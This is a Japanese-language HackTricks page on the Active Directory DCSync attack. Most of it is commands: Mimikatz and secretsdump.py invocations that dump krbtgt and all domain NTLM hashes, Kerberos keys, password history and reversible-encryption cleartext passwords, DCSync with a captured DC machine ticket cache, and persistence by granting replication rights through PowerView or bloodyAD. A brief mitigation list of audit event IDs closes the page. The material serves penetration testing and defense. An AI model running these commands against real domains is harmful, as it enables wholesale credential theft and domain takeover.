# DCSync

{{#include ../../banners/hacktricks-training.md}}

## DCSync

**DCSync**権限がある場合、ドメイン自体に対して次の権限を持つことになります: **DS-Replication-Get-Changes**、**Replicating Directory Changes All**、および **Replicating Directory Changes In Filtered Set**。<sup>[[3]](#references)</sup>

**DCSync に関する重要事項:**

- **DCSync 攻撃は、ドメイン コントローラーの動作を模倣し、他のドメイン コントローラーに情報の複製を要求します**。これは Directory Replication Service Remote Protocol（MS-DRSR）を使用します。MS-DRSR は Active Directory の正規かつ必要な機能であるため、停止または無効化することはできません。
- 既定では、必要な特権を持つのは **Domain Admins、Enterprise Admins、Administrators、Domain Controllers** グループのみです。
- 実際には、**完全な DCSync** には、ドメイン名前付けコンテキストに対する **`DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All`** が必要です。`DS-Replication-Get-Changes-In-Filtered-Set` は、これらと一緒に委任されることが一般的ですが、単独では、krbtgt の完全なダンプよりも、**機密属性 / RODC によってフィルターされる属性**（たとえば、従来の LAPS 形式のシークレット）の同期に関係します。<sup>[[2]](#references)</sup>
- アカウントのパスワードが可逆暗号化で保存されている場合、Mimikatz でパスワードを平文で取得できます

### <span class="translation-source-anchor" id="enumeration"></span>列挙

これらの権限を持つユーザーを `powerview` で確認します:

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{($_.ObjectType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ActiveDirectoryRights -match 'WriteDacl')}
```

DCSync 権限を持つ**既定以外のプリンシパル**に絞り込む場合は、組み込みのレプリケーション対応グループを除外し、想定外の trustee のみを確認します:

```powershell
$domainDN = "DC=dollarcorp,DC=moneycorp,DC=local"
$default = "Domain Controllers|Enterprise Domain Controllers|Domain Admins|Enterprise Admins|Administrators"
Get-ObjectAcl -DistinguishedName $domainDN -ResolveGUIDs |
  Where-Object {
    $_.ObjectType -match 'replication-get' -or
    $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl'
  } |
  Where-Object { $_.IdentityReference -notmatch $default } |
  Select-Object IdentityReference,ObjectType,ActiveDirectoryRights
```

### <span class="translation-source-anchor" id="exploit-locally"></span>ローカルで悪用

```bash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\krbtgt"'
```

### <span class="translation-source-anchor" id="exploit-remotely"></span>リモートで悪用

```bash
secretsdump.py -just-dc <user>:<password>@<ipaddress> -outputfile dcsync_hashes
[-just-dc-user <USERNAME>] #To get only of that user
[-ldapfilter '(adminCount=1)'] #Or scope the dump to objects matching an LDAP filter
[-just-dc-ntlm] #Only NTLM material, faster/cleaner when you don't need Kerberos keys
[-pwd-last-set] #To see when each account's password was last changed
[-user-status] #Show if the account is enabled/disabled while dumping
[-history] #To dump password history, may be helpful for offline password cracking
```

対象を絞った実践例:<sup>[[1]](#references)</sup>

```bash
# Only the krbtgt account
secretsdump.py -just-dc-user krbtgt <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Only privileged objects selected through LDAP
secretsdump.py -just-dc-ntlm -ldapfilter '(adminCount=1)' <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Add metadata and password history for cracking/reuse analysis
secretsdump.py -just-dc-ntlm -history -pwd-last-set -user-status <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
```

### <span class="translation-source-anchor" id="dcsync-using-a-captured-dc-machine-tgt-ccache"></span>キャプチャした DC マシン TGT（ccache）を使用した DCSync

ドメイン コントローラー上のサービスを調査する際は、ローカルでのサービス ID とネットワーク上での ID を区別してください。[Microsoft の説明](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/configure-windows-service-accounts-and-permissions)によると、SQL Server の仮想アカウント（`NT SERVICE\...`）は、ホスト コンピューター アカウントとしてネットワーク リソースにアクセスします。ドメイン コントローラー上では、このため DC マシン アカウントがレプリケーション権限の確認に関係する場合があります。ただし、サービスへの足掛かりだけでは、エクスポート可能なマシン TGT や、DCSync 認証に使える認証情報があるとは限りません。これを攻撃経路と見なす前に、実際のサービス ID、送信認証コンテキスト、利用可能なチケットまたは認証情報、および有効なレプリケーション権限を確認してください。

非制約委任のエクスポートモードを使うシナリオでは、ドメイン コントローラーのマシン TGT（例: `DC1$@DOMAIN`（`krbtgt@DOMAIN` 用））をキャプチャできる場合があります。その後、その ccache を使って DC として認証し、パスワードなしで DCSync を実行できます。<sup>[[5]](#references)</sup>

```bash
# Generate a krb5.conf for the realm (helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# netexec helper using KRB5CCNAME
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Or Impacket with Kerberos from ccache
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

運用上の注意:

- **Impacket の Kerberos 経路では、DRSUAPI 呼び出しの前に SMB にアクセスします**。環境で**SPN ターゲット名の検証**が強制されている場合、完全なダンプは `Policy SPN target name validation might be restricting full DRSUAPI dump. Try -just-dc-user` で失敗することがあります。
- その場合は、まず対象 DC の **`cifs/<dc>`** サービス チケットを要求するか、すぐに必要なアカウントに対して **`-just-dc-user`** を使用してください。
- レプリケーション権限が下位のものしかない場合でも、LDAP/DirSync形式の同期によって、完全なkrbtgtレプリケーションを行わずに、**機密**属性や**RODCでフィルターされる**属性（旧式の`ms-Mcs-AdmPwd`など）が漏えいすることがあります。<sup>[[2]](#references)</sup>

`-just-dc`は3つのファイルを生成します：

- 1つは**NTLMハッシュ**を含みます
- 1つは**Kerberosキー**を含みます
- 1つは、[**可逆暗号化**](https://docs.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/store-passwords-using-reversible-encryption)が有効に設定されたアカウントのNTDSにある、平文パスワードを含みます。可逆暗号化が有効なユーザーは、次の方法で取得できます：

  ```bash
  Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} |select samaccountname,useraccountcontrol
  ```

### <span class="translation-source-anchor" id="persistence"></span>永続化

ドメイン管理者であれば、PowerViewを使って任意のユーザーにこれらの権限を付与できます：<sup>[[3]](#references)</sup>

```bash
Add-ObjectAcl -TargetDistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -PrincipalSamAccountName username -Rights DCSync -Verbose
```

Linuxのオペレーターも`bloodyAD`で同じことができます：

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASSWORD>' add dcsync <TRUSTEE>
```

次に、出力の中でこれらの権限を探し、**ユーザーに3つの権限が正しく割り当てられたか確認**できます（「ObjectType」フィールド内に権限名が表示されるはずです）：

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{$_.IdentityReference -match "student114"}
```

### <span class="translation-source-anchor" id="mitigation"></span>緩和策

- セキュリティイベントID 4662（オブジェクトの監査ポリシーを有効にする必要があります）– オブジェクトに対して操作が実行されました<sup>[[4]](#references)</sup>
- セキュリティイベントID 5136（オブジェクトの監査ポリシーを有効にする必要があります）– ディレクトリサービスオブジェクトが変更されました
- セキュリティイベントID 4670（オブジェクトの監査ポリシーを有効にする必要があります）– オブジェクトのアクセス許可が変更されました
- AD ACL Scanner - ACLの作成レポートを生成し、比較します。[https://github.com/canix1/ADACLScanner](https://github.com/canix1/ADACLScanner)

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Impacket変更履歴](https://github.com/fortra/impacket/blob/master/ChangeLog.md)
- [2] [DirSync：Get-ChangesおよびGet-Changes-In-Filtered-Setのレプリケーション権限を活用する](https://simondotsh.com/infosec/2022/07/11/dirsync.html)
- [3] [DCSync：ドメインコントローラーからパスワードハッシュをダンプする](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/dump-password-hashes-from-domain-controller-with-dcsync)
- [4] [DCSync](https://yojimbosecurity.ninja/dcsync/)
- [5] [HTB：Delegate — SYSVOLの認証情報 → 標的型Kerberoast → 制約なしの委任 → DCSyncでDAへ](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)

{{#include ../../banners/hacktricks-training.md}}
